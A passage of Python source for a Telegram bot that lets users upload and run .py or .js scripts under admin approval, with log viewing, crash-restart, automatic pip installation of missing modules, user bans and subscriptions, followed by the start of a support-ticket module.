    def _try_run(attempt: int = 1, max_attempts: int = 6) -> Tuple[bool, str]:
        log_path = os.path.join(folder, f"{os.path.splitext(fn)[0]}.log")
        try:
            lf = open(log_path, "a", encoding="utf-8", errors="ignore")
        except Exception as e:
            return False, f"log open: {e}"
        try:
            pr = subprocess.Popen(
                [sys.executable, path],
                cwd=folder,
                stdout=lf,
                stderr=subprocess.STDOUT,
                stdin=subprocess.DEVNULL,
            )
        except Exception as e:
            try:
                lf.close()
            except Exception:
                pass
            return False, str(e)[:200]
        # smoke check
        time.sleep(1.5)
        if pr.poll() is not None:
            try:
                lf.flush()
            except Exception:
                pass
            try:
                with open(log_path, "r", encoding="utf-8", errors="ignore") as rh:
                    tail = rh.read()[-2000:]
            except Exception:
                tail = ""
            try:
                lf.close()
            except Exception:
                pass
            m = re.search(
                r"(?:ModuleNotFoundError|ImportError): (?:No module named ['\"](.+?)['\"]|cannot import name .+ from ['\"](.+?)['\"])",
                tail,
            )
            if m and attempt < max_attempts:
                mod = (m.group(1) or m.group(2) or "").split(".")[0]
                if mod:
                    ok, info = host_pip_install(mod)
                    if ok:
                        return _try_run(attempt + 1, max_attempts)
                    # try raw pip name once
                    ok2, info2 = host_pip_install(mod.replace("_", "-"))
                    if ok2:
                        return _try_run(attempt + 1, max_attempts)
                    return False, f"missing module {mod}: {info}"
            return False, f"exited early:\n{tail[-500:]}"
        key = host_script_key(owner, fn)
        host_bot_scripts[key] = {
            "process": pr,
            "log_file": lf,
            "path": path,
            "folder": folder,
            "auto_guard": True,
            "owner": owner,
            "fn": fn,
        }
        msg = "started"
        if pre:
            msg += f" · deps: {pre}"
        return True, msg

    return _try_run(1)


def host_start_js(path: str, owner: int, folder: str, fn: str) -> Tuple[bool, str]:
    fn = os.path.basename(fn or path or "script.js")
    path, folder = host_resolve_script(owner, fn)
    if host_is_running(owner, fn):
        return False, "already running"
    if not os.path.isfile(path):
        return False, f"file missing: {path}"
    log_path = os.path.join(folder, f"{os.path.splitext(fn)[0]}.log")
    try:
        lf = open(log_path, "a", encoding="utf-8", errors="ignore")
        pr = subprocess.Popen(
            ["node", path],
            cwd=folder,
            stdout=lf,
            stderr=subprocess.STDOUT,
            stdin=subprocess.DEVNULL,
        )
    except FileNotFoundError:
        return False, "node not installed"
    except Exception as e:
        return False, str(e)[:200]
    time.sleep(1.0)
    if pr.poll() is not None:
        try:
            lf.close()
        except Exception:
            pass
        return False, "js exited early"
    host_bot_scripts[host_script_key(owner, fn)] = {
        "process": pr,
        "log_file": lf,
        "path": path,
        "folder": folder,
        "auto_guard": True,
        "owner": owner,
        "fn": fn,
    }
    return True, "started"


def host_persist_pending(aid: str, ap: dict):
    host_pending[aid] = ap
    try:
        conn = _host_db()
        conn.execute(
            "INSERT OR REPLACE INTO host_pending"
            "(approval_id,user_id,file_name,file_type,file_path,user_folder,is_zip,timestamp,username)"
            " VALUES(?,?,?,?,?,?,?,?,?)",
            (
                aid,
                ap["user_id"],
                ap["file_name"],
                ap["file_type"],
                ap["file_path"],
                ap["user_folder"],
                1 if ap.get("is_zip") else 0,
                ap.get("timestamp") or time.time(),
                ap.get("username") or "",
            ),
        )
        conn.commit()
        conn.close()
    except Exception as e:
        logger.warning("host_persist_pending: %s", e)


def host_delete_pending(aid: str):
    host_pending.pop(aid, None)
    try:
        conn = _host_db()
        conn.execute("DELETE FROM host_pending WHERE approval_id=?", (aid,))
        conn.commit()
        conn.close()
    except Exception as e:
        logger.warning("host_delete_pending: %s", e)


def hosting_menu_kb(user_id: int = 0):
    rows = [
        [styled_button("UPLOAD SCRIPT", "host_upload_help", icon="rocket")],
        [styled_button("MY FILES", "host_my_files", icon="search")],
        [styled_button("RUNNING STATUS", "host_status", icon="online")],
    ]
    if user_id in ADMIN_IDS:
        rows.append([styled_button("PENDING APPROVALS", "host_pending", icon="hourglass")])
        rows.append(
            [
                styled_button("HOST BAN", "host_ban_user", icon="alert"),
                styled_button("HOST UNBAN", "host_unban_user", icon="check"),
            ]
        )
        rows.append([styled_button("RUN ALL", "host_run_all", icon="zap")])
        rows.append(
            [
                styled_button("ADD SUB", "host_addsub", icon="gift"),
                styled_button("REM SUB", "host_remsub", icon="cross"),
            ]
        )
    rows.append([styled_button("MAIN MENU", "main_home", icon="back")])
    return InlineKeyboardMarkup(rows)


def _host_files_kb(uid: int):
    files = host_user_files.get(int(uid), [])
    rows = []
    for fn, ft in files[:25]:
        running = "ON" if host_is_running(uid, fn) else "OFF"
        short = fn if len(fn) <= 28 else fn[:25] + "..."
        rows.append(
            [InlineKeyboardButton(f"[{running}] {short}", callback_data=f"host_file:{fn[:40]}")]
        )
        rows.append(
            [
                styled_button("START", f"host_start:{fn[:40]}", icon="rocket"),
                styled_button("STOP", f"host_stop:{fn[:40]}", icon="cross"),
                styled_button("LOGS", f"host_log:{fn[:40]}", icon="search"),
                styled_button("DEL", f"host_del:{fn[:40]}", icon="trash"),
            ]
        )
    if not rows:
        rows.append([styled_button("No files yet", "host_upload_help", icon="warn")])
    rows.append([styled_button("BACK", "mode_hosting", icon="back")])
    return InlineKeyboardMarkup(rows)


def host_log_path(owner: int, fn: str) -> str:
    """Path to stdout log for a hosted script."""
    folder = host_user_folder(owner)
    base = os.path.splitext(os.path.basename(fn))[0]
    return os.path.join(folder, f"{base}.log")


def host_read_log_tail(owner: int, fn: str, max_chars: int = 3500) -> str:
    path = host_log_path(owner, fn)
    if not os.path.isfile(path):
        return "(no log file yet — start the bot first)"
    try:
        size = os.path.getsize(path)
        with open(path, "rb") as fh:
            if size > max_chars:
                fh.seek(max(0, size - max_chars))
                data = fh.read()
            else:
                data = fh.read()
        text = data.decode("utf-8", errors="ignore")
        # if we seek mid-file, drop partial first line
        if size > max_chars and "\n" in text:
            text = text.split("\n", 1)[-1]
        text = text.strip()
        if not text:
            return "(log empty)"
        if size > max_chars:
            return "…\n" + text
        return text
    except Exception as e:
        return f"(log read error: {e})"


async def host_crash_guard_loop():
    while True:
        try:
            await asyncio.sleep(40)
            for key, info in list(host_bot_scripts.items()):
                pr = info.get("process")
                if not pr or not info.get("auto_guard"):
                    continue
                alive = True
                try:
                    if psutil:
                        p = psutil.Process(pr.pid)
                        alive = p.is_running() and p.status() != psutil.STATUS_ZOMBIE
                    else:
                        alive = pr.poll() is None
                except Exception:
                    alive = False
                if alive:
                    continue
                path = info.get("path")
                folder = info.get("folder")
                owner = info.get("owner")
                fn = info.get("fn")
                host_bot_scripts.pop(key, None)
                if path and folder and owner and fn and os.path.isfile(path):
                    logger.info("host guard restart %s", key)
                    if fn.endswith(".js"):
                        host_start_js(path, int(owner), folder, fn)
                    else:
                        host_start_script(path, int(owner), folder, fn)
        except asyncio.CancelledError:
            raise
        except Exception as e:
            logger.warning("host_crash_guard: %s", e)


async def hosting_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    try:
        await q.answer()
    except Exception:
        pass
    uid = q.from_user.id if q.from_user else 0
    data = q.data or ""
    try:
        await _hosting_callback_inner(q, context, uid, data)
    except Exception as exc:
        logger.exception("hosting_callback: %s", exc)
        try:
            await _safe_edit_callback_message(q, 
                f"{pe('cross')} Hosting error. Try again.",
                parse_mode="HTML",
                reply_markup=hosting_menu_kb(uid),
            )
        except Exception:
            pass


async def _hosting_callback_inner(q, context, uid: int, data: str):
    if host_is_banned(uid) and uid not in ADMIN_IDS:
        await _safe_edit_callback_message(q, 
            f"{pe('cross')} You are <b>banned</b> from hosting.",
            parse_mode="HTML",
            reply_markup=main_home_kb(uid),
        )
        return

    if data == "mode_hosting":
        set_mode(uid, "hosting")
        lim = host_file_limit(uid)
        used = host_file_count(uid)
        lim_s = "∞" if lim >= 99999 else str(lim)
        exp = host_subscriptions.get(uid)
        sub_txt = (
            exp.strftime("%Y-%m-%d")
            if exp and exp > datetime.now()
            else "Free"
        )
        await _safe_edit_callback_message(q, 
            f"{pe('rocket')} <b>BOT HOSTING</b>\n\n"
            f"{pe('pin')} Files: <b>{used}/{lim_s}</b>\n"
            f"{pe('key')} Plan: <b>{html_escape(sub_txt)}</b>\n\n"
            f"Upload <code>.py</code> / <code>.js</code> / <code>.zip</code>\n"
            f"Admin approval for non-admin uploads.\n\n"
            f"{pe('shield')} <b>VIP ALL IN ONE</b>",
            parse_mode="HTML",
            reply_markup=hosting_menu_kb(uid),
        )
        return

    if data == "host_upload_help":
        context.user_data["host_expect_file"] = True
        await _safe_edit_callback_message(q, 
            f"{pe('rocket')} <b>UPLOAD</b>\n\n"
            f"Abhi <code>.py</code> / <code>.js</code> / <code>.zip</code> file bhejo.\n"
            f"Max {HOST_MAX_UPLOAD_MB}MB · Limit {host_file_count(uid)}/{host_file_limit(uid)}",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("BACK", "mode_hosting", icon="back")]]
            ),
        )
        return

    if data == "host_my_files":
        await _safe_edit_callback_message(q, 
            f"{pe('search')} <b>MY FILES</b> ({host_file_count(uid)})\n"
            f"START / STOP / DEL",
            parse_mode="HTML",
            reply_markup=_host_files_kb(uid),
        )
        return

    if data == "host_status":
        running = []
        for fn, _ft in host_user_files.get(uid, []):
            if host_is_running(uid, fn):
                running.append(fn)
        body = (
            f"{pe('online')} <b>RUNNING</b> ({len(running)})\n\n"
            + ("\n".join(f"• <code>{html_escape(x)}</code>" for x in running[:30]) or "— none —")
        )
        await _safe_edit_callback_message(q, 
            body, parse_mode="HTML", reply_markup=hosting_menu_kb(uid)
        )
        return


    if data.startswith("host_file:"):
        fn = data.split(":", 1)[1]
        match = next((x for x in host_user_files.get(uid, []) if x[0][:40] == fn or x[0].startswith(fn)), None)
        if not match:
            await q.answer("Not found", show_alert=True)
            return
        real_fn, ft = match[0], match[1]
        running = host_is_running(uid, real_fn)
        log_p = host_log_path(uid, real_fn)
        log_size = os.path.getsize(log_p) if os.path.isfile(log_p) else 0
        await _safe_edit_callback_message(
            q,
            f"{pe('rocket')} <b>FILE</b>\n\n"
            f"<code>{html_escape(real_fn)}</code>\n"
            f"Type: <b>{html_escape(ft)}</b>\n"
            f"Status: <b>{'RUNNING' if running else 'STOPPED'}</b>\n"
            f"Log: <code>{log_size}</code> bytes\n\n"
            f"START / STOP / LOGS / DEL",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [
                    [
                        styled_button("START", f"host_start:{fn}", icon="rocket"),
                        styled_button("STOP", f"host_stop:{fn}", icon="cross"),
                    ],
                    [
                        styled_button("VIEW LOGS", f"host_log:{fn}", icon="search"),
                        styled_button("REFRESH LOG", f"host_log:{fn}", icon="online"),
                    ],
                    [
                        styled_button("DELETE", f"host_del:{fn}", icon="trash"),
                        styled_button("BACK", "host_my_files", icon="back"),
                    ],
                ]
            ),
        )
        return

    if data.startswith("host_log:"):
        fn = data.split(":", 1)[1]
        match = next((x for x in host_user_files.get(uid, []) if x[0][:40] == fn or x[0].startswith(fn)), None)
        if not match:
            await q.answer("Not found", show_alert=True)
            return
        real_fn = match[0]
        # flush open log handle if running
        key = host_script_key(uid, real_fn)
        info = host_bot_scripts.get(key) or {}
        lf = info.get("log_file")
        try:
            if lf and hasattr(lf, "flush"):
                lf.flush()
        except Exception:
            pass
        tail = host_read_log_tail(uid, real_fn, max_chars=3500)
        # Telegram message limit safety
        body = (
            f"{pe('search')} <b>LOGS</b> · <code>{html_escape(real_fn)}</code>\n\n"
            f"<pre>{html_escape(tail[:3500])}</pre>"
        )
        await _safe_edit_callback_message(
            q,
            body,
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [
                    [
                        styled_button("REFRESH", f"host_log:{fn}", icon="online"),
                        styled_button("DOWNLOAD", f"host_logdl:{fn}", icon="down"),
                    ],
                    [
                        styled_button("FILE", f"host_file:{fn}", icon="pin"),
                        styled_button("MY FILES", "host_my_files", icon="back"),
                    ],
                ]
            ),
        )
        return

    if data.startswith("host_logdl:"):
        fn = data.split(":", 1)[1]
        match = next((x for x in host_user_files.get(uid, []) if x[0][:40] == fn or x[0].startswith(fn)), None)
        if not match:
            await q.answer("Not found", show_alert=True)
            return
        real_fn = match[0]
        key = host_script_key(uid, real_fn)
        info = host_bot_scripts.get(key) or {}
        lf = info.get("log_file")
        try:
            if lf and hasattr(lf, "flush"):
                lf.flush()
        except Exception:
            pass
        log_p = host_log_path(uid, real_fn)
        if not os.path.isfile(log_p) or os.path.getsize(log_p) == 0:
            await q.answer("Log empty / missing", show_alert=True)
            return
        try:
            # send last ~512KB if huge
            size = os.path.getsize(log_p)
            send_path = log_p
            tmp = None
            if size > 512 * 1024:
                tmp = log_p + ".tail.txt"
                with open(log_p, "rb") as rh:
                    rh.seek(-512 * 1024, os.SEEK_END)
                    chunk = rh.read()
                with open(tmp, "wb") as wh:
                    wh.write(chunk)
                send_path = tmp
            with open(send_path, "rb") as fh:
                await context.bot.send_document(
                    chat_id=q.message.chat_id,
                    document=fh,
                    filename=f"{os.path.splitext(real_fn)[0]}_log.txt",
                    caption=f"📜 Log · {real_fn}",
                )
            if tmp and os.path.isfile(tmp):
                try:
                    os.remove(tmp)
                except OSError:
                    pass
            await q.answer("Log sent")
        except Exception as e:
            await q.answer(f"Send failed: {str(e)[:80]}", show_alert=True)
        return

    if data.startswith("host_start:"):
        fn = data.split(":", 1)[1]
        match = next((x for x in host_user_files.get(uid, []) if x[0].startswith(fn) or x[0][:40] == fn), None)
        if not match and uid in ADMIN_IDS:
            # admin can start others? keep user-scoped
            pass
        if not match:
            await q.answer("File not found", show_alert=True)
            return
        real_fn, ft = match
        real_fn = os.path.basename(real_fn)
        path, folder = host_resolve_script(uid, real_fn)
        await _safe_edit_callback_message(q, f"{pe('hourglass')} Starting <code>{html_escape(real_fn)}</code>...", parse_mode="HTML")
        if ft == "js" or real_fn.endswith(".js"):
            ok, msg = await asyncio.to_thread(host_start_js, path, uid, folder, real_fn)
        else:
            ok, msg = await asyncio.to_thread(host_start_script, path, uid, folder, real_fn)
        flag = pe("check") if ok else pe("cross")
        await _safe_edit_callback_message(q, 
            f"{flag} <b>{'STARTED' if ok else 'FAILED'}</b>\n<code>{html_escape(real_fn)}</code>\n{html_escape(msg)[:500]}",
            parse_mode="HTML",
            reply_markup=_host_files_kb(uid),
        )
        return

    if data.startswith("host_stop:"):
        fn = data.split(":", 1)[1]
        match = next((x for x in host_user_files.get(uid, []) if x[0][:40] == fn or x[0].startswith(fn)), None)
        if not match:
            await q.answer("Not found", show_alert=True)
            return
        real_fn = match[0]
        host_kill_script(uid, real_fn)
        await _safe_edit_callback_message(q, 
            f"{pe('check')} Stopped <code>{html_escape(real_fn)}</code>",
            parse_mode="HTML",
            reply_markup=_host_files_kb(uid),
        )
        return

    if data.startswith("host_del:"):
        fn = data.split(":", 1)[1]
        match = next((x for x in host_user_files.get(uid, []) if x[0][:40] == fn or x[0].startswith(fn)), None)
        if not match:
            await q.answer("Not found", show_alert=True)
            return
        real_fn = match[0]
        host_kill_script(uid, real_fn)
        host_remove_file_db(uid, real_fn)
        try:
            os.remove(os.path.join(host_user_folder(uid), real_fn))
        except Exception:
            pass
        await _safe_edit_callback_message(q, 
            f"{pe('check')} Deleted <code>{html_escape(real_fn)}</code>",
            parse_mode="HTML",
            reply_markup=_host_files_kb(uid),
        )
        return

    if data == "host_pending" and uid in ADMIN_IDS:
        if not host_pending:
            await _safe_edit_callback_message(q, 
                f"{pe('check')} No pending uploads.",
                parse_mode="HTML",
                reply_markup=hosting_menu_kb(uid),
            )
            return
        lines = [f"{pe('hourglass')} <b>PENDING</b> ({len(host_pending)})\n"]
        rows = []
        for aid, ap in list(host_pending.items())[:20]:
            lines.append(
                f"• <code>{aid[:8]}</code> user <code>{ap['user_id']}</code> "
                f"<code>{html_escape(ap['file_name'])}</code>"
            )
            rows.append(
                [
                    styled_button("OK", f"host_approve:{aid}", icon="check"),
                    styled_button("NO", f"host_reject:{aid}", icon="cross"),
                ]
            )
        rows.append([styled_button("BACK", "mode_hosting", icon="back")])
        await _safe_edit_callback_message(q, 
            "\n".join(lines),
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(rows),
        )
        return

    if data.startswith("host_approve:") and uid in ADMIN_IDS:
        aid = data.split(":", 1)[1]
        ap = host_pending.get(aid)
        if not ap:
            await q.answer("Gone", show_alert=True)
            return
        owner = int(ap["user_id"])
        fn = ap["file_name"]
        ft = ap["file_type"]
        host_add_file_db(owner, fn, ft)
        host_delete_pending(aid)
        try:
            await context.bot.send_message(
                owner,
                f"{pe('check')} File <code>{html_escape(fn)}</code> approved. Hosting → MY FILES se start karo.",
                parse_mode="HTML",
            )
        except Exception:
            pass
        await _safe_edit_callback_message(q, 
            f"{pe('check')} Approved <code>{html_escape(fn)}</code>",
            parse_mode="HTML",
            reply_markup=hosting_menu_kb(uid),
        )
        return

    if data.startswith("host_reject:") and uid in ADMIN_IDS:
        aid = data.split(":", 1)[1]
        ap = host_pending.get(aid)
        if not ap:
            await q.answer("Gone", show_alert=True)
            return
        try:
            if os.path.isfile(ap.get("file_path") or ""):
                os.remove(ap["file_path"])
        except Exception:
            pass
        owner = int(ap["user_id"])
        fn = ap["file_name"]
        host_delete_pending(aid)
        try:
            await context.bot.send_message(
                owner,
                f"{pe('cross')} File <code>{html_escape(fn)}</code> rejected by admin.",
                parse_mode="HTML",
            )
        except Exception:
            pass
        await _safe_edit_callback_message(q, 
            f"{pe('cross')} Rejected <code>{html_escape(fn)}</code>",
            parse_mode="HTML",
            reply_markup=hosting_menu_kb(uid),
        )
        return

    if data == "host_ban_user" and uid in ADMIN_IDS:
        context.user_data["host_admin_action"] = "ban"
        await _safe_edit_callback_message(q, 
            f"{pe('alert')} Host ban — user ID bhejo:",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("BACK", "mode_hosting", icon="back")]]
            ),
        )
        return

    if data == "host_unban_user" and uid in ADMIN_IDS:
        context.user_data["host_admin_action"] = "unban"
        await _safe_edit_callback_message(q, 
            f"{pe('check')} Host unban — user ID bhejo:",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("BACK", "mode_hosting", icon="back")]]
            ),
        )
        return

    if data == "host_addsub" and uid in ADMIN_IDS:
        context.user_data["host_admin_action"] = "addsub"
        await _safe_edit_callback_message(q, 
            f"{pe('gift')} Format: <code>USER_ID DAYS</code>\nExample: <code>123456 30</code>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("BACK", "mode_hosting", icon="back")]]
            ),
        )
        return

    if data == "host_remsub" and uid in ADMIN_IDS:
        context.user_data["host_admin_action"] = "remsub"
        await _safe_edit_callback_message(q, 
            f"{pe('cross')} Remove sub — user ID bhejo:",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup(
                [[styled_button("BACK", "mode_hosting", icon="back")]]
            ),
        )
        return

    if data == "host_run_all" and uid in ADMIN_IDS:
        await _safe_edit_callback_message(q, f"{pe('hourglass')} Starting all scripts...", parse_mode="HTML")
        started = 0
        for tuid, files in list(host_user_files.items()):
            if host_is_banned(tuid):
                continue
            folder = host_user_folder(tuid)
            for fn, ft in files:
                if host_is_running(tuid, fn):
                    continue
                fn = os.path.basename(fn)
                path, folder = host_resolve_script(tuid, fn)
                if not os.path.isfile(path):
                    continue
                if ft == "js" or fn.endswith(".js"):
                    ok, _ = await asyncio.to_thread(host_start_js, path, tuid, folder, fn)
                else:
                    ok, _ = await asyncio.to_thread(host_start_script, path, tuid, folder, fn)
                if ok:
                    started += 1
                await asyncio.sleep(0.35)
        await _safe_edit_callback_message(q, 
            f"{pe('check')} Run-all done. Started: <b>{started}</b>",
            parse_mode="HTML",
            reply_markup=hosting_menu_kb(uid),
        )
        return


async def handle_hosting_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    """Admin host actions: ban / unban / addsub / remsub."""
    action = context.user_data.get("host_admin_action")
    if not action:
        return False
    msg = update.message
    if not msg or not msg.text:
        return False
    uid = msg.from_user.id if msg.from_user else 0
    if uid not in ADMIN_IDS:
        context.user_data.pop("host_admin_action", None)
        return False
    text = msg.text.strip()
    context.user_data.pop("host_admin_action", None)

    if action == "ban":
        try:
            tid = int(re.sub(r"\D", "", text) or "0")
        except ValueError:
            tid = 0
        if tid <= 0:
            await msg.reply_text(f"{pe('cross')} Invalid ID.", parse_mode="HTML")
            return True
        if host_ban(tid):
            await msg.reply_text(
                f"{pe('check')} Host-banned <code>{tid}</code>",
                parse_mode="HTML",
                reply_markup=hosting_menu_kb(uid),
            )
        else:
            await msg.reply_text(
                f"{pe('cross')} Cannot ban admin/owner.",
                parse_mode="HTML",
                reply_markup=hosting_menu_kb(uid),
            )
        return True

    if action == "unban":
        try:
            tid = int(re.sub(r"\D", "", text) or "0")
        except ValueError:
            tid = 0
        if host_unban(tid):
            await msg.reply_text(
                f"{pe('check')} Unbanned <code>{tid}</code>",
                parse_mode="HTML",
                reply_markup=hosting_menu_kb(uid),
            )
        else:
            await msg.reply_text(
                f"{pe('warn')} Not in ban list.",
                parse_mode="HTML",
                reply_markup=hosting_menu_kb(uid),
            )
        return True

    if action == "addsub":
        parts = text.split()
        try:
            tid = int(parts[0])
            days = int(parts[1])
        except Exception:
            await msg.reply_text(
                f"{pe('cross')} Format: <code>USER_ID DAYS</code>",
                parse_mode="HTML",
            )
            return True
        if tid <= 0 or days <= 0:
            await msg.reply_text(f"{pe('cross')} Invalid.", parse_mode="HTML")
            return True
        cur = host_subscriptions.get(tid)
        start = cur if cur and cur > datetime.now() else datetime.now()
        exp = start + timedelta(days=days)
        host_save_sub(tid, exp)
        await msg.reply_text(
            f"{pe('check')} Sub <code>{tid}</code> → {exp:%Y-%m-%d}",
            parse_mode="HTML",
            reply_markup=hosting_menu_kb(uid),
        )
        try:
            await context.bot.send_message(
                tid,
                f"{pe('gift')} Hosting sub active until <b>{exp:%Y-%m-%d}</b>",
                parse_mode="HTML",
            )
        except Exception:
            pass
        return True

    if action == "remsub":
        try:
            tid = int(re.sub(r"\D", "", text) or "0")
        except ValueError:
            tid = 0
        host_remove_sub(tid)
        await msg.reply_text(
            f"{pe('check')} Sub removed for <code>{tid}</code>",
            parse_mode="HTML",
            reply_markup=hosting_menu_kb(uid),
        )
        return True

    return False


async def hosting_document_handler(update, context, msg, user_id) -> bool:
    """Handle .py/.js/.zip upload for hosting. Returns True if consumed."""
    doc = msg.document
    if not doc:
        return False
    # only when user is in hosting mode or expects file
    mode = USER_MODES.get(user_id) if "USER_MODES" in globals() else None
    expect = context.user_data.get("host_expect_file")
    # also accept if caption/filename and mode hosting
    if not expect and mode != "hosting" and context.user_data.get("mode") != "hosting":
        # soft accept: any py/js/zip in private when hosting feature used recently
        if not (doc.file_name or "").lower().endswith((".py", ".js", ".zip")):
            return False
        # if not hosting mode, don't steal checker docs
        if mode not in (None, "hosting") and mode in ("check", "decode", "otp"):
            return False
        if mode != "hosting" and not expect:
            return False

    if host_is_banned(user_id) and user_id not in ADMIN_IDS:
        await msg.reply_text(
            f"{pe('cross')} Banned from hosting.", parse_mode="HTML"
        )
        return True

    raw_name = doc.file_name or "file.py"
    fn = os.path.basename(raw_name.replace("\\", "/")).strip()
    if not fn or fn in (".", ".."):
        await msg.reply_text(f"{pe('cross')} Invalid name.", parse_mode="HTML")
        return True
    ext = os.path.splitext(fn)[1].lower()
    if ext not in (".py", ".js", ".zip"):
        await msg.reply_text(
            f"{pe('cross')} Only .py / .js / .zip", parse_mode="HTML"
        )
        return True
    if (doc.file_size or 0) > HOST_MAX_UPLOAD_MB * 1024 * 1024:
        await msg.reply_text(
            f"{pe('cross')} Max {HOST_MAX_UPLOAD_MB}MB", parse_mode="HTML"
        )
        return True

    lim = host_file_limit(user_id)
    if host_file_count(user_id) >= lim:
        await msg.reply_text(
            f"{pe('warn')} Limit reached ({host_file_count(user_id)}/{lim})",
            parse_mode="HTML",
        )
        return True

    if any(x[0] == fn for x in host_user_files.get(user_id, [])):
        await msg.reply_text(
            f"{pe('warn')} Same name already exists. Delete first.",
            parse_mode="HTML",
        )
        return True

    status = await msg.reply_text(
        f"{pe('hourglass')} Downloading <code>{html_escape(fn)}</code>...",
        parse_mode="HTML",
    )
    try:
        tg_file = await context.bot.get_file(doc.file_id)
        folder = host_user_folder(user_id)
        fn = os.path.basename(fn)
        dest = os.path.abspath(os.path.join(folder, fn))
        await tg_file.download_to_drive(custom_path=dest)
    except Exception as e:
        await status.edit_text(f"{pe('cross')} Download failed: {e}", parse_mode="HTML")
        return True

    context.user_data.pop("host_expect_file", None)

    if ext == ".zip":
        # extract py/js only
        try:
            with zipfile.ZipFile(dest, "r") as zf:
                names = [
                    n
                    for n in zf.namelist()
                    if n.lower().endswith((".py", ".js")) and not n.endswith("/")
                ]
                if not names:
                    await status.edit_text(
                        f"{pe('cross')} Zip me .py/.js nahi mila.", parse_mode="HTML"
                    )
                    return True
                # take first script
                inner = names[0]
                base = os.path.basename(inner)
                target = os.path.join(folder, base)
                with zf.open(inner) as src, open(target, "wb") as out:
                    out.write(src.read())
                fn = base
                dest = target
                ext = os.path.splitext(fn)[1].lower()
        except Exception as e:
            await status.edit_text(f"{pe('cross')} Zip error: {e}", parse_mode="HTML")
            return True

    ft = "js" if ext == ".js" else "py"

    # admins auto-approve
    if user_id in ADMIN_IDS:
        host_add_file_db(user_id, fn, ft)
        await status.edit_text(
            f"{pe('check')} Saved <code>{html_escape(fn)}</code>\n"
            f"MY FILES se START karo.",
            parse_mode="HTML",
            reply_markup=hosting_menu_kb(user_id),
        )
        return True

    # pending approval
    aid = uuid.uuid4().hex[:12]
    host_persist_pending(
        aid,
        {
            "user_id": user_id,
            "file_name": fn,
            "file_type": ft,
            "file_path": dest,
            "user_folder": folder,
            "is_zip": 0,
            "timestamp": time.time(),
            "username": (msg.from_user.username if msg.from_user else "") or "",
        },
    )
    await status.edit_text(
        f"{pe('hourglass')} Uploaded · waiting admin approval\n"
        f"<code>{html_escape(fn)}</code>",
        parse_mode="HTML",
        reply_markup=hosting_menu_kb(user_id),
    )
    for admin in list(ADMIN_IDS):
        try:
            caption = (
                f"{pe('bell')} <b>HOST UPLOAD · APPROVAL</b>\n"
                f"User: <code>{user_id}</code>\n"
                f"File: <code>{html_escape(fn)}</code>\n"
                f"Type: <code>{ft}</code>\n"
                f"ID: <code>{aid}</code>\n\n"
                f"Script attached — review then APPROVE / REJECT."
            )
            kb = InlineKeyboardMarkup(
                [
                    [
                        styled_button("APPROVE", f"host_approve:{aid}", icon="check"),
                        styled_button("REJECT", f"host_reject:{aid}", icon="cross"),
                    ]
                ]
            )
            # send actual script file to admin
            if os.path.isfile(dest):
                try:
                    with open(dest, "rb") as doc:
                        await context.bot.send_document(
                            chat_id=admin,
                            document=doc,
                            filename=fn,
                            caption=caption,
                            parse_mode="HTML",
                            reply_markup=kb,
                        )
                    continue
                except Exception as send_exc:
                    logger.warning("host admin file send: %s", send_exc)
            await context.bot.send_message(
                admin, caption, parse_mode="HTML", reply_markup=kb
            )
        except Exception:
            pass
    return True


# Compatibility aliases
async def handle_host_admin_text(update, context):
    return await handle_hosting_text(update, context)

HOSTING_APPROVED = set()


def is_hosting_approved(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    return not host_is_banned(user_id)


def approve_hosting(user_id: int) -> dict:
    return {"success": True, "reason": "per-file"}


def revoke_hosting(user_id: int) -> dict:
    host_ban(int(user_id))
    return {"success": True}




# ============================================================
# SUPPORT TICKETS
# ============================================================
_ticket_lock = asyncio.Lock()


def _load_tickets() -> List[dict]:
    try:
        with open(TICKETS_FILE, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        if isinstance(data, list):
            return data
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        pass
    return []


def _save_tickets(tickets: List[dict]):
    try:
        with open(TICKETS_FILE, "w", encoding="utf-8") as fh:
            json.dump(tickets, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save tickets: %s", exc)


TICKETS: List[dict] = _load_tickets()


def _next_ticket_id() -> int:
    if not TICKETS:
        return 1
    return max(int(t.get("id") or 0) for t in TICKETS) + 1


def create_ticket(user_id: int, username: str, message: str) -> dict:
    ticket = {
        "id": _next_ticket_id(),
        "user_id": int(user_id),
        "username": username or "",
        "message": message,
        "status": "open",
        "created_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        "replies": [],
    }
    TICKETS.append(ticket)
    _save_tickets(TICKETS)
    return ticket


def get_ticket(ticket_id: int) -> Optional[dict]:
    for t in TICKETS:
        if int(t.get("id") or 0) == int(ticket_id):
            return t
    return None


def close_ticket(ticket_id: int) -> bool:
    t = get_ticket(ticket_id)
    if not t:
        return False
    t["status"] = "closed"
    _save_tickets(TICKETS)
    return True


def add_ticket_reply(ticket_id: int, by: str, text: str) -> bool:
    t = get_ticket(ticket_id)
    if not t:
        return False
    t.setdefault("replies", []).append({
        "by": by,
        "text": text,
        "at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
    })
    _save_tickets(TICKETS)
    return True


async def ticket_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    data = q.data or ""
    uid = q.from_user.id

    if data == "raise_ticket":
        if is_banned(uid) and uid not in ADMIN_IDS:
            await _safe_edit_callback_message(q, "🚫 You are banned.")
            return
        context.user_data["awaiting_ticket"] = True
        await _safe_edit_callback_message(q, 
            f"✉️ <b>RAISE A TICKET</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Apna issue / message likh kar bhejo.\n"
            f"Admin ko turant notify ho jayega.\n\n"
            f"Cancel: /start\n\n"
            f"🛡 <b>VIP ALL IN ONE BOT</b>",
            parse_mode="HTML",
